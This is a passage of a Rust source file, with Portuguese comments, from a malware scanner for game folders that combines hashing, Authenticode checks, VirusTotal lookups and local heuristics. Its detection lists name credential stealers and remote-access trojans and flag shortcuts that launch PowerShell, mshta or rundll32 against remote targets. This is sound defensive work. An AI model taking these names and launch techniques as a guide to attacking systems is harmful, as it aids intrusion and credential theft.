//! Pipeline de scan dos jogos: inventario, heuristicas locais, veredito, DB e relatorios.
use crate::core::config::Config;
use crate::core::game_deps::DependencyReport;
use crate::core::paths;
use crate::core::proc;
use crate::core::tasks::TaskCtx;
use crate::core::virustotal::{VTClient, VTResult};
use crate::core::{game_deps, windows_tools};
use chrono::Local;
use rusqlite::{params, Connection, OptionalExtension};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Condvar, Mutex};
use std::time::Duration;
use walkdir::WalkDir;

pub const PE_EXTS: &[&str] = &[
    "exe", "dll", "scr", "pif", "com", "msi", "sys", "cpl", "ocx", "drv",
];
pub const SCRIPT_EXTS: &[&str] = &[
    "bat", "cmd", "ps1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "lnk", "url", "reg", "inf",
];
pub const RISK_VT_EXTS: &[&str] = &[
    "exe", "dll", "scr", "pif", "com", "msi", "jar", "bat", "cmd", "ps1", "vbs", "vbe", "js",
    "jse", "wsf", "hta", "lnk",
];
pub const ARCHIVE_EXTS: &[&str] = &["zip", "rar", "7z", "iso", "img", "cab", "tar", "gz"];

const RUNTIME_HINTS: &[&str] = &[
    "unityplayer",
    "monobleedingedge",
    "_data\\managed",
    "_data\\plugins",
    "steam_api",
    "steamapps",
    "redist",
    "vcredist",
    "directx",
    "dotnet",
    "physx",
    "oalinst",
    "bink2w64",
    "fmod",
    "crashhandler",
    "easyanticheat",
    "eac_",
    "battleye",
    "beclient",
    "gog",
    "galaxy",
    "launcher",
    "createdump",
];

/// Nomes de arquivo de emuladores/ativadores conhecidos (FP tipico de jogo pirata).
/// Comparado apenas com o NOME do arquivo: pastas como "Rune Factory" nao podem virar FP.
const CRACK_FILE_MARKERS: &[&str] = &[
    "steam_api.dll",
    "steam_api64.dll",
    "steam_api_o.dll",
    "steamclient.dll",
    "steamclient64.dll",
    "coldclientloader",
    "coldclient",
    "goldberg",
    "steamemu",
    "smartsteamemu",
    "greenluma",
    "cream_api",
    "onlinefix",
    "online-fix",
    "steamless",
    "steamstub",
    "0xdeadc0de",
];

const SUSPICIOUS_NAME_MARKERS: &[&str] = &[
    "mimikatz",
    "keylog",
    "stealer",
    "ransom",
    "njrat",
    "quasarrat",
    "cryptolocker",
    "lazagne",
    "xworm",
    "remcos",
    "asyncrat",
    "darkcomet",
    "netwire",
    "hawkeye",
    "agenttesla",
];

pub fn ext_of(path: &Path) -> String {
    path.extension()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_lowercase()
}

pub fn is_pe_ext(ext: &str) -> bool {
    PE_EXTS.contains(&ext.to_ascii_lowercase().as_str())
}
pub fn is_script_ext(ext: &str) -> bool {
    SCRIPT_EXTS.contains(&ext.to_ascii_lowercase().as_str())
}
pub fn is_vt_risk_ext(ext: &str) -> bool {
    RISK_VT_EXTS.contains(&ext.to_ascii_lowercase().as_str())
}

/// Deteccao de PE: "MZ" + e_lfanew valido + assinatura "PE\0\0".
pub fn is_pe_file(path: &Path) -> bool {
    let Ok(mut f) = std::fs::File::open(path) else {
        return false;
    };
    let mut dos = [0u8; 64];
    if f.read_exact(&mut dos).is_err() {
        return false;
    }
    if &dos[0..2] != b"MZ" {
        return false;
    }
    let lfanew = u32::from_le_bytes([dos[0x3c], dos[0x3d], dos[0x3e], dos[0x3f]]) as u64;
    if lfanew < 0x40 || lfanew > 1024 * 1024 {
        return false;
    }
    if f.seek(SeekFrom::Start(lfanew)).is_err() {
        return false;
    }
    let mut sig = [0u8; 4];
    if f.read_exact(&mut sig).is_err() {
        return false;
    }
    &sig == b"PE\0\0"
}

pub fn is_pe_bytes(bytes: &[u8]) -> bool {
    if bytes.len() < 0x40 || &bytes[0..2] != b"MZ" {
        return false;
    }
    let off = u32::from_le_bytes([bytes[0x3c], bytes[0x3d], bytes[0x3e], bytes[0x3f]]) as usize;
    off + 4 <= bytes.len() && &bytes[off..off + 4] == b"PE\0\0"
}

/// Hash SHA-256 em streaming (arquivos grandes sem carregar tudo na RAM).
pub fn sha256_file(path: &Path) -> Result<String, String> {
    let mut f = std::fs::File::open(path).map_err(|e| format!("{}: {e}", path.display()))?;
    let mut hasher = Sha256::new();
    let mut buf = vec![0u8; 1024 * 1024];
    loop {
        let n = f.read(&mut buf).map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Ok(format!("{:x}", hasher.finalize()))
}

pub fn sha256_bytes(bytes: &[u8]) -> String {
    let mut h = Sha256::new();
    h.update(bytes);
    format!("{:x}", h.finalize())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn label(&self) -> &'static str {
        match self {
            Severity::Info => "informativo",
            Severity::Low => "baixo",
            Severity::Medium => "médio",
            Severity::High => "alto",
            Severity::Critical => "crítico",
        }
    }
    pub fn color(&self) -> eframe::egui::Color32 {
        use eframe::egui::Color32;
        match self {
            Severity::Info => Color32::from_rgb(140, 160, 185),
            Severity::Low => Color32::from_rgb(120, 180, 255),
            Severity::Medium => Color32::from_rgb(245, 190, 80),
            Severity::High => Color32::from_rgb(255, 120, 90),
            Severity::Critical => Color32::from_rgb(255, 70, 70),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub category: String,
    pub severity: Severity,
    pub title: String,
    pub detail: String,
    #[serde(default)]
    pub path: Option<String>,
    #[serde(default)]
    pub hash: Option<String>,
    #[serde(default)]
    pub rule: String,
    #[serde(default)]
    pub accepted: bool,
}

impl Finding {
    pub fn new(
        category: &str,
        severity: Severity,
        rule: &str,
        title: &str,
        detail: impl Into<String>,
        path: Option<&Path>,
    ) -> Self {
        Self {
            category: category.to_string(),
            severity,
            title: title.to_string(),
            detail: detail.into(),
            path: path.map(|p| p.to_string_lossy().into_owned()),
            hash: None,
            rule: rule.to_string(),
            accepted: false,
        }
    }
    pub fn with_hash(mut self, hash: &str) -> Self {
        if !hash.is_empty() {
            self.hash = Some(hash.to_string());
        }
        self
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FileEntry {
    pub path: PathBuf,
    pub rel: String,
    pub size: u64,
    pub sha256: String,
    pub is_pe: bool,
    pub ext: String,
    pub risk: bool,
    pub hashed: bool,
    #[serde(default)]
    pub signature: Option<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct InventorySummary {
    pub total_files: usize,
    pub total_bytes: u64,
    pub hashed_files: usize,
    pub skipped_large: usize,
    pub pe_files: usize,
    pub risk_files: usize,
    pub vt_queue_files: usize,
    pub scripts: usize,
    pub archives: usize,
    pub signed_valid: usize,
    pub signed_invalid: usize,
    pub unsigned: usize,
}

#[derive(Debug, Clone)]
pub struct ScanOptions {
    /// 0 = sem limite; acima disso o arquivo entra no inventario sem hash.
    pub hash_max_bytes: u64,
    pub include_all_vt: bool,
    pub skip_authenticode: bool,
}

impl Default for ScanOptions {
    fn default() -> Self {
        Self {
            hash_max_bytes: 0,
            include_all_vt: false,
            skip_authenticode: false,
        }
    }
}

fn rel_path(root: &Path, p: &Path) -> String {
    p.strip_prefix(root)
        .unwrap_or(p)
        .to_string_lossy()
        .replace('/', "\\")
}

pub fn collect_inventory(
    root: &Path,
    opts: &ScanOptions,
    task: Option<&TaskCtx>,
    progress: &mut dyn FnMut(usize, usize, &str),
) -> Result<Vec<FileEntry>, String> {
    if !root.is_dir() {
        return Err(format!("pasta nao encontrada: {}", root.display()));
    }
    let files: Vec<PathBuf> = WalkDir::new(root)
        .follow_links(false)
        .into_iter()
        .filter_map(Result::ok)
        .filter(|e| e.file_type().is_file())
        .map(|e| e.path().to_path_buf())
        .collect();
    let total = files.len();
    let mut out = Vec::with_capacity(total);
    for (i, p) in files.iter().enumerate() {
        if task.map(|t| t.cancelled()).unwrap_or(false) {
            return Err("cancelado".into());
        }
        let meta = match std::fs::metadata(p) {
            Ok(m) => m,
            Err(_) => continue,
        };
        let size = meta.len();
        let ext = ext_of(p);
        let pe = is_pe_file(p);
        let risk = pe || is_vt_risk_ext(&ext);
        let mut hashed = true;
        let sha = if opts.hash_max_bytes > 0 && size > opts.hash_max_bytes {
            hashed = false;
            String::new()
        } else {
            sha256_file(p).unwrap_or_default()
        };
        if i % 25 == 0 || i + 1 == total {
            progress(i + 1, total, "Inventariando arquivos e calculando SHA-256");
        }
        out.push(FileEntry {
            path: p.clone(),
            rel: rel_path(root, p),
            size,
            sha256: sha,
            is_pe: pe,
            ext,
            risk,
            hashed,
            signature: None,
        });
    }
    Ok(out)
}

/// Script PowerShell que consulta as assinaturas Authenticode e devolve um JSON (1 linha).
/// Usado pelo caminho "streaming" (permite cancelar no meio do lote).
const AUTHENTICODE_PS_JSON: &str = r#"
$out = @()
foreach ($p in @($paths)) {
  try {
    $s = Get-AuthenticodeSignature -LiteralPath $p -ErrorAction Stop
    $out += [pscustomobject]@{ path = $p; status = [string]$s.Status; signer = if ($s.SignerCertificate) { [string]$s.SignerCertificate.Subject } else { '' } }
  } catch {
    $out += [pscustomobject]@{ path = $p; status = 'Erro'; signer = '' }
  }
}
if ($out.Count -eq 0) { '[]' } else { ConvertTo-Json -InputObject @($out) -Depth 4 -Compress }
"#;

/// Variante do script que devolve os objetos (a conversao para JSON e feita pelo
/// `run_ps_json`). Usada como reserva quando o caminho streaming falha.
const AUTHENTICODE_PS_OBJECTS: &str = r#"
$out = @()
foreach ($p in @($paths)) {
  try {
    $s = Get-AuthenticodeSignature -LiteralPath $p -ErrorAction Stop
    $out += [pscustomobject]@{ path = $p; status = [string]$s.Status; signer = if ($s.SignerCertificate) { [string]$s.SignerCertificate.Subject } else { '' } }
  } catch {
    $out += [pscustomobject]@{ path = $p; status = 'Erro'; signer = '' }
  }
}
$out
"#;

/// Converte a saida JSON do script Authenticode numa lista de objetos.
fn parse_authenticode_json(v: &Value) -> Vec<Value> {
    match v {
        Value::Array(a) => a.clone(),
        Value::Null => vec![],
        other => vec![other.clone()],
    }
}

/// Consulta Authenticode em lote via PowerShell. Retorna mapa caminho -> status (Valid/NotSigned/...).
pub fn authenticode_batch(paths: &[PathBuf]) -> HashMap<String, String> {
    authenticode_batch_with_progress(paths, None, &mut |_, _, _| {}).unwrap_or_default()
}

/// Igual a `authenticode_batch`, mas com progresso e cancelamento.
///
/// Processa os arquivos em lotes de 25 e reporta a etapa antes e depois de cada lote.
/// O PowerShell roda em modo "streaming": cancelar a task encerra o processo na hora.
/// Retorna `Err("cancelado")` se a tarefa for cancelada.
pub fn authenticode_batch_with_progress(
    paths: &[PathBuf],
    task: Option<&TaskCtx>,
    progress: &mut dyn FnMut(usize, usize, &str),
) -> Result<HashMap<String, String>, String> {
    let mut out = HashMap::new();
    let chunks: Vec<&[PathBuf]> = paths.chunks(25).collect();
    let total_chunks = chunks.len();
    for (ci, chunk) in chunks.iter().enumerate() {
        if task.map(|t| t.cancelled()).unwrap_or(false) {
            return Err("cancelado".into());
        }
        let first = ci * 25 + 1;
        let last = first + chunk.len().saturating_sub(1);
        progress(
            ci,
            total_chunks,
            &format!(
                "Verificando assinaturas Authenticode: arquivo {first} de {}",
                paths.len()
            ),
        );
        let list: Vec<String> = chunk
            .iter()
            .map(|p| p.to_string_lossy().into_owned())
            .collect();
        let params = json!({ "paths": list });

        // Caminho principal: streaming (o cancelamento derruba o PowerShell imediatamente).
        let mut buf = String::new();
        let r = proc::run_ps_streaming(AUTHENTICODE_PS_JSON, Some(&params), task, &mut |line| {
            buf.push_str(line);
            buf.push('\n');
        });
        if r.canceled || task.map(|t| t.cancelled()).unwrap_or(false) {
            return Err("cancelado".into());
        }
        // A ultima linha JSON da saida (o stderr do PowerShell pode vir intercalado).
        let last_line = buf
            .lines()
            .rev()
            .map(|l| l.trim())
            .find(|l| l.starts_with('[') || l.starts_with('{'))
            .unwrap_or("")
            .to_string();
        let items = serde_json::from_str::<Value>(&last_line)
            .ok()
            .map(|v| parse_authenticode_json(&v));

        let items = match items {
            Some(items) => items,
            None => {
                // Reserva: o caminho antigo (sem streaming), para nao perder as assinaturas
                // se o PowerShell responder de um jeito inesperado.
                match proc::run_ps_json(AUTHENTICODE_PS_OBJECTS, Some(&params), 120) {
                    Ok(v) => parse_authenticode_json(&v),
                    Err(_) => Vec::new(),
                }
            }
        };

        for item in items {
            if let (Some(p), Some(s)) = (item["path"].as_str(), item["status"].as_str()) {
                out.insert(p.to_string(), s.to_string());
            }
        }
        progress(
            ci + 1,
            total_chunks,
            &format!(
                "Verificando assinaturas Authenticode: arquivo {last} de {}",
                paths.len()
            ),
        );
    }
    Ok(out)
}

pub fn is_crack_fp_path(rel_or_path: &str) -> bool {
    let low = rel_or_path.to_lowercase().replace('/', "\\");
    let fname = low.rsplit('\\').next().unwrap_or(&low);
    if fname.starts_with("steam_api") && fname.ends_with(".dll") {
        return true;
    }
    CRACK_FILE_MARKERS.iter().any(|m| fname.contains(m))
}

pub fn is_runtime_path(rel: &str) -> bool {
    let low = rel.to_lowercase().replace('/', "\\");
    RUNTIME_HINTS.iter().any(|h| low.contains(h))
}

pub fn is_installer_name(name: &str) -> bool {
    let n = name.to_lowercase();
    [
        "setup",
        "redist",
        "vcredist",
        "dxsetup",
        "dxwebsetup",
        "physx",
        "oalinst",
        "unins",
        "install",
        "dotnet",
        "directx",
    ]
    .iter()
    .any(|k| n.contains(k))
}

/// Nome de arquivo tipico de ativador/crack/trainer. Casa por TOKEN do nome do arquivo
/// (separado por pontuacao/espacos), nao por substring: "Ativar.bat" casa, "patcher.dll" nao.
pub fn is_activator_name(name: &str) -> bool {
    let n = name.to_lowercase();
    const TOKENS: &[&str] = &[
        "crack",
        "trainer",
        "keygen",
        "ativador",
        "ativacao",
        "ativação",
        "ativar",
        "activate",
        "activation",
        "patch",
        "nosteam",
        "online-fix",
        "onlinefix",
        "goldberg",
        "cream_api",
        "steamemu",
        "smartsteamemu",
        "coldclient",
    ];
    let tokens: Vec<&str> = n
        .split(|c: char| !c.is_alphanumeric())
        .filter(|s| !s.is_empty())
        .collect();
    TOKENS.iter().any(|m| tokens.iter().any(|t| t == m))
}

/// Extensoes de isca usadas em nomes com dupla extensao ("foto.jpg.exe").
const DECOY_EXTS: &[&str] = &[
    "pdf", "jpg", "jpeg", "png", "gif", "bmp", "webp", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
    "txt", "rtf", "csv", "mp3", "mp4", "avi", "mkv", "mov", "wav", "wmv", "flv", "zip", "rar",
    "7z", "iso", "img", "lnk", "url", "html", "htm", "ini", "log", "reg",
];

fn has_bidi_control(name: &str) -> bool {
    name.chars()
        .any(|c| matches!(c as u32, 0x202A..=0x202E | 0x2066..=0x2069))
}

/// Dupla extensao: ex. "foto.jpg.exe" ou "doc.pdf.scr". Nomes legitimos com pontos
/// ("My.Game.exe", "setup.x64.exe") NAO contam: o segmento anterior precisa ser uma extensao de isca.
pub fn has_double_extension(name: &str) -> bool {
    if has_bidi_control(name) {
        return true;
    }
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() < 3 {
        return false;
    }
    let last = parts[parts.len() - 1].to_lowercase();
    let prev = parts[parts.len() - 2].to_lowercase();
    if prev.is_empty() || last.is_empty() {
        return false;
    }
    let danger = PE_EXTS.contains(&last.as_str()) || SCRIPT_EXTS.contains(&last.as_str());
    danger && DECOY_EXTS.contains(&prev.as_str())
}

/// Le strings de um .lnk (ASCII e UTF-16LE) e decide se e suspeito.
pub fn lnk_suspicion(path: &Path) -> Option<(Severity, String)> {
    // Le no maximo 1 MB: um .lnk gigante colocado na pasta do jogo nao pode consumir a RAM do scan.
    let f = std::fs::File::open(path).ok()?;
    let mut bytes = Vec::new();
    f.take(1024 * 1024).read_to_end(&mut bytes).ok()?;
    let ascii: String = bytes
        .iter()
        .map(|b| {
            if (0x20..0x7f).contains(b) {
                *b as char
            } else {
                ' '
            }
        })
        .collect();
    let mut utf16 = String::new();
    let mut i = 0;
    while i + 1 < bytes.len() {
        let code = u16::from_le_bytes([bytes[i], bytes[i + 1]]);
        if code >= 0x20 && code < 0x7f {
            utf16.push(code as u8 as char);
        } else {
            utf16.push(' ');
        }
        i += 2;
    }
    let all = format!("{ascii}\n{utf16}").to_lowercase();
    let mut hits = Vec::new();
    for (key, label) in [
        ("powershell", "PowerShell"),
        ("cmd.exe", "cmd.exe"),
        ("cmd /c", "cmd /c"),
        ("wscript", "wscript"),
        ("cscript", "cscript"),
        ("mshta", "mshta"),
        ("rundll32", "rundll32"),
        ("regsvr32", "regsvr32"),
        ("http://", "URL http"),
        ("https://", "URL https"),
        ("\\\\", "caminho UNC"),
    ] {
        if all.contains(key) {
            hits.push(label);
        }
    }
    if hits.is_empty() {
        return None;
    }
    let has_shell = hits.iter().any(|h| {
        [
            "PowerShell",
            "cmd.exe",
            "cmd /c",
            "wscript",
            "cscript",
            "mshta",
            "rundll32",
            "regsvr32",
        ]
        .contains(h)
    });
    let has_target = hits
        .iter()
        .any(|h| h.starts_with("URL") || *h == "caminho UNC");
    if has_shell && has_target {
        Some((
            Severity::High,
            format!(
                "Atalho executa interpretador com alvo externo: {}",
                hits.join(", ")
            ),
        ))
    } else if has_shell {
        Some((
            Severity::High,
            format!(
                "Atalho aponta para interpretador de comandos: {}",
                hits.join(", ")
            ),
        ))
    } else {
        Some((
            Severity::Medium,
            format!("Atalho aponta para destino externo: {}", hits.join(", ")),
        ))
    }
}

/// Bytes iniciais para analise de strings (limite de 8 MB).
pub fn read_head(path: &Path, max: usize) -> Vec<u8> {
    let Ok(f) = std::fs::File::open(path) else {
        return Vec::new();
    };
    let mut buf = Vec::new();
    let _ = f.take(max as u64).read_to_end(&mut buf);
    buf
}

/// Heuristicas locais (todas).
///
/// Esta funcao e a soma de [`heuristic_findings_pre`] (que roda em paralelo,
/// antes das assinaturas) e [`heuristic_findings_signature`] (que depende da
/// assinatura Authenticode). A ordem dos achados e a mesma do fluxo sequencial.
pub fn heuristic_findings(entries: &[FileEntry]) -> Vec<Finding> {
    let mut findings = heuristic_findings_pre(entries);
    findings.extend(heuristic_findings_signature(entries));
    findings
}

/// Heuristicas que **nao** dependem da assinatura Authenticode.
///
/// Roda em paralelo com a validacao de assinaturas.
pub fn heuristic_findings_pre(entries: &[FileEntry]) -> Vec<Finding> {
    let mut findings = Vec::new();
    for e in entries {
        let name = e
            .path
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_string();
        // 1. dupla extensao
        if has_double_extension(&name) {
            findings.push(Finding::new("heuristica", Severity::High, "double_ext", "Dupla extensão suspeita",
                format!("O arquivo '{name}' usa extensão dupla para se disfarçar de documento/mídia."), Some(&e.path)).with_hash(&e.sha256));
        }
        // 3. .lnk suspeito
        if e.ext == "lnk" {
            if let Some((sev, detail)) = lnk_suspicion(&e.path) {
                findings.push(
                    Finding::new(
                        "heuristica",
                        sev,
                        "lnk_suspicious",
                        "Atalho .lnk suspeito",
                        detail,
                        Some(&e.path),
                    )
                    .with_hash(&e.sha256),
                );
            }
        }
    }
    findings
}

/// Heuristicas que dependem da assinatura Authenticode.
///
/// Roda depois da etapa de assinaturas (no mesmo grupo da analise de
/// dependencias). A regra 6 evita duplicar o achado da regra 4.
pub fn heuristic_findings_signature(entries: &[FileEntry]) -> Vec<Finding> {
    let mut findings = Vec::new();
    for e in entries {
        let name = e
            .path
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_string();
        let lname = name.to_lowercase();
        // Um PE renomeado continua visível. Uma cadeia Authenticode validada pelo
        // Windows reduz o peso desta heurística isolada, sem neutralizar outros sinais.
        if e.is_pe && !is_pe_ext(&e.ext) {
            let signed_valid = e.signature.as_deref() == Some("Valid");
            findings.push(
                Finding::new(
                    "heuristica",
                    if signed_valid { Severity::Low } else { Severity::High },
                    "pe_hidden_ext",
                    "Executável PE com extensão não-executável",
                    if signed_valid {
                        format!("'{name}' contém cabeçalho PE e usa '.{}'. O Windows validou a assinatura Authenticode; o nome/extensão incomum continua visível como sinal de baixo risco.", e.ext)
                    } else {
                        format!("'{name}' tem cabeçalho PE (executável Windows) mas extensão '.{}'. Não há uma assinatura Authenticode válida confirmada.", e.ext)
                    },
                    Some(&e.path),
                )
                .with_hash(&e.sha256),
            );
        }
        // 4. executavel nao assinado fora de runtime conhecido
        if let Some(sig) = &e.signature {
            if e.is_pe
                && (sig == "NotSigned"
                    || sig == "HashMismatch"
                    || sig == "NotTrusted"
                    || sig == "UnknownError")
            {
                if is_installer_name(&name) {
                    findings.push(Finding::new("assinatura", Severity::Low, "installer_unsigned", "Instalador/redistribuível sem assinatura válida",
                        format!("'{name}' tem assinatura Authenticode '{sig}'; redistribuíveis legítimos costumam ser assinados."), Some(&e.path)).with_hash(&e.sha256));
                } else if is_activator_name(&name) || is_crack_fp_path(&e.rel) {
                    findings.push(Finding::new("assinatura", Severity::Info, "crack_unsigned", "Artefato de crack/ativação sem assinatura",
                        format!("'{name}' parece ser crack/ativador/emu (assinatura '{sig}') — típico de jogos piratas, informativo."), Some(&e.path)).with_hash(&e.sha256));
                } else if !is_runtime_path(&e.rel) {
                    findings.push(Finding::new("assinatura", Severity::Info, "unsigned_exe", "Executável sem assinatura válida",
                        format!("'{name}' tem assinatura '{sig}' e está fora de pasta de runtime conhecida."), Some(&e.path)).with_hash(&e.sha256));
                }
            }
        }
        // 5. nomes de ferramentas maliciosas conhecidas
        for marker in SUSPICIOUS_NAME_MARKERS {
            if lname.contains(marker) || e.rel.to_lowercase().contains(marker) {
                findings.push(
                    Finding::new(
                        "heuristica",
                        Severity::High,
                        "suspicious_name",
                        "Nome de ferramenta maliciosa conhecida",
                        format!("O caminho '{}' contém o marcador '{}'.", e.rel, marker),
                        Some(&e.path),
                    )
                    .with_hash(&e.sha256),
                );
                break;
            }
        }
        // 6. artefato de crack/trainer (informativo) — somente pelo nome do arquivo
        if is_activator_name(&name) {
            // evita duplicar com o achado de assinatura
            if !findings.iter().any(|f| {
                f.rule == "crack_unsigned"
                    && f.path.as_deref() == Some(e.path.to_string_lossy().as_ref())
            }) {
                findings.push(Finding::new("crack", Severity::Info, "crack_artifact", "Artefato de crack/ativação/trainer",
                    format!("'{}' tem nome típico de ativador/crack/trainer; verifique comportamento e dependências antes de confiar.", e.rel),
                    Some(&e.path)).with_hash(&e.sha256));
            }
        }
    }
    findings
}

/// Converte resultado do VT em achados locais (respeitando FP de crack).
pub fn vt_findings(entries: &[FileEntry], vt_results: &[VTResult]) -> Vec<Finding> {
    let by_hash: HashMap<&str, &FileEntry> = entries
        .iter()
        .filter(|e| !e.sha256.is_empty())
        .map(|e| (e.sha256.as_str(), e))
        .collect();
    let mut out = Vec::new();
    for r in vt_results {
        if r.status == "enviado" || r.status == "nao_encontrado" {
            continue;
        }
        let Some(e) = by_hash.get(r.id.as_str()) else {
            continue;
        };
        let crack = is_crack_fp_path(&e.rel);
        if r.malicious > 0 || r.suspicious > 0 {
            // Detecção isolada (1–2 engines de muitos) é comum em builds não oficiais/
            // modificadas: o hash muda e heurísticas genéricas acusam falso positivo.
            // Só vira "Ameaça" com mais engines ou com o Defender.
            let mut low_isolated =
                r.engines >= 10 && r.malicious > 0 && r.malicious <= 2 && r.suspicious <= 2;
            if r.malicious == 0 && r.engines >= 10 && r.suspicious <= 2 {
                low_isolated = true;
            }
            let sev = if crack && r.malicious > 0 && r.malicious <= 3 {
                Severity::Info
            } else if low_isolated {
                Severity::Low
            } else if r.malicious > 0 {
                Severity::High
            } else if crack && r.suspicious <= 3 {
                Severity::Info
            } else {
                Severity::Medium
            };
            let title = if crack && r.malicious > 0 && r.malicious <= 3 {
                "Provável falso positivo de crack (informativo)"
            } else if low_isolated && r.malicious > 0 {
                "VirusTotal: detecção isolada (provável falso positivo)"
            } else if low_isolated {
                "VirusTotal: sinalização isolada (baixo risco)"
            } else if r.malicious > 0 {
                "VirusTotal: detectado como malicioso"
            } else {
                "VirusTotal: sinalizado como suspeito"
            };
            let extra = if low_isolated {
                " — detecção isolada de baixo risco; comum em builds não oficiais/modificadas (o hash muda) e não confirma ameaça sozinha. Confira origem/assinatura/Defender."
            } else {
                ""
            };
            out.push(Finding::new("virustotal", sev, "vt_detection", title,
                format!("{}: {} malicioso(s), {} suspeito(s) de {} engines{}. Link: https://www.virustotal.com/gui/file/{}",
                    e.rel, r.malicious, r.suspicious, r.engines, extra, e.sha256),
                Some(&e.path)).with_hash(&e.sha256));
        }
    }
    out
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum Verdict {
    Limpo,
    Suspeito,
    Ameaca,
    Inconclusivo,
}

impl Verdict {
    pub fn label(&self) -> &'static str {
        match self {
            Verdict::Limpo => "Limpo",
            Verdict::Suspeito => "Suspeito",
            Verdict::Ameaca => "Ameaça",
            Verdict::Inconclusivo => "Inconclusivo",
        }
    }
    pub fn color(&self) -> eframe::egui::Color32 {
        use eframe::egui::Color32;
        match self {
            Verdict::Limpo => Color32::from_rgb(80, 200, 120),
            Verdict::Suspeito => Color32::from_rgb(245, 190, 80),
            Verdict::Ameaca => Color32::from_rgb(255, 90, 90),
            Verdict::Inconclusivo => Color32::from_rgb(150, 165, 185),
        }
    }
}

/// Veredito a partir dos achados (ja filtrados por aceites) e cobertura dos scanners.
///
/// `vt_enabled` diz se a etapa do VirusTotal foi usada no scan. Quando o
/// usuario **desligou** o VirusTotal, a app nao pode sugerir "configure a chave
/// do VirusTotal" — a mensagem reflete as coberturas realmente desativadas.
#[allow(clippy::too_many_arguments)]
pub fn compute_verdict(
    findings: &[Finding],
    defender_ran: bool,
    defender_detected: bool,
    vt_enabled: bool,
    vt_key_present: bool,
    vt_checked: usize,
    vt_queue: usize,
    vt_malicious_files: usize,
    vt_suspicious_files: usize,
    vt_pending_quota: usize,
) -> (Verdict, String) {
    if defender_detected || vt_malicious_files > 0 {
        return (Verdict::Ameaca, format!("Defender detectou ameaça: {defender_detected}; arquivos maliciosos no VirusTotal: {vt_malicious_files}"));
    }
    let has_high = findings.iter().any(|f| f.severity >= Severity::High);
    let has_medium = findings.iter().any(|f| f.severity >= Severity::Medium);
    if has_high {
        let n = findings
            .iter()
            .filter(|f| f.severity >= Severity::High)
            .count();
        return (
            Verdict::Suspeito,
            format!("{n} achado(s) de severidade alta (ativação/evasão/downloader/dependência)"),
        );
    }
    if has_medium || vt_suspicious_files > 0 {
        return (Verdict::Suspeito, format!("achados médios ou suspeita no VirusTotal (arquivos suspeitos: {vt_suspicious_files})"));
    }
    let coverage_ok = defender_ran
        || (vt_enabled
            && vt_key_present
            && vt_queue > 0
            && vt_checked >= vt_queue
            && vt_pending_quota == 0);
    if coverage_ok {
        let mut reason = String::from("Nenhuma ameaça encontrada");
        if !defender_ran {
            reason.push_str(" (heurísticas + VirusTotal; Defender não executado)");
        }
        let low_isolated = findings
            .iter()
            .filter(|f| f.rule == "vt_detection" && f.severity == Severity::Low)
            .count();
        if low_isolated > 0 {
            reason.push_str(&format!(
                "; {} detecção(ões) isolada(s) no VirusTotal (baixo risco, provável falso positivo)",
                low_isolated
            ));
        }
        (Verdict::Limpo, reason)
    } else if vt_enabled && vt_key_present && vt_pending_quota > 0 {
        (
            Verdict::Inconclusivo,
            format!(
                "Scan parcial: {} arquivo(s) pendentes por cota no VirusTotal",
                vt_pending_quota
            ),
        )
    } else if vt_enabled && vt_key_present && vt_queue > 0 && vt_checked < vt_queue {
        (Verdict::Inconclusivo, format!("Scan parcial: {} de {} arquivo(s) da fila do VirusTotal consultados (teto por scan/cota)", vt_checked, vt_queue))
    } else if !vt_enabled && !defender_ran {
        (
            Verdict::Inconclusivo,
            "Sem cobertura antivírus: o VirusTotal e o Defender foram desligados neste scan \
             (só heurísticas e dependências)"
                .into(),
        )
    } else if !vt_enabled {
        (
            Verdict::Inconclusivo,
            "Cobertura parcial: o VirusTotal foi desligado neste scan (o Defender foi executado)"
                .into(),
        )
    } else {
        (Verdict::Inconclusivo, "Sem cobertura suficiente: configure a chave do VirusTotal e/ou rode o scan do Defender".into())
    }
}

/// Recalcula o veredito de um relatorio ja emitido (ex.: depois de aceitar/remover um FP).
pub fn recompute_verdict(report: &ScanReport) -> (Verdict, String) {
    let effective = effective_findings(&report.findings);
    let defender_ran = report.defender.as_ref().map(|d| d.ran).unwrap_or(false);
    let defender_detected = report
        .defender
        .as_ref()
        .map(|d| !d.detections.is_empty() || d.exit_code == 2)
        .unwrap_or(false);
    let vt_malicious_files = effective
        .iter()
        .filter(|f| f.rule == "vt_detection" && f.severity == Severity::High)
        .count();
    let vt_suspicious_files = effective
        .iter()
        .filter(|f| f.rule == "vt_detection" && f.severity == Severity::Medium)
        .count();
    compute_verdict(
        &effective,
        defender_ran,
        defender_detected,
        report.vt_enabled,
        report.vt_key_present,
        report.vt_checked,
        report.vt_queue,
        vt_malicious_files,
        vt_suspicious_files,
        report.vt_pending_quota,
    )
}

/// Filtra achados aceitos (por hash ou caminho) e marca `accepted`.
pub fn apply_accepted(findings: &[Finding], accepted_keys: &HashSet<String>) -> Vec<Finding> {
    findings
        .iter()
        .map(|f| {
            let mut f2 = f.clone();
            let by_hash = f
                .hash
                .as_ref()
                .map(|h| accepted_keys.contains(&h.to_lowercase()))
                .unwrap_or(false);
            let by_path = f
                .path
                .as_ref()
                .map(|p| {
                    let low = p.to_lowercase();
                    accepted_keys.contains(&low)
                        || accepted_keys.contains(&format!("rule:{}:{}", f.rule, low))
                })
                .unwrap_or(false);
            f2.accepted = by_hash || by_path;
            f2
        })
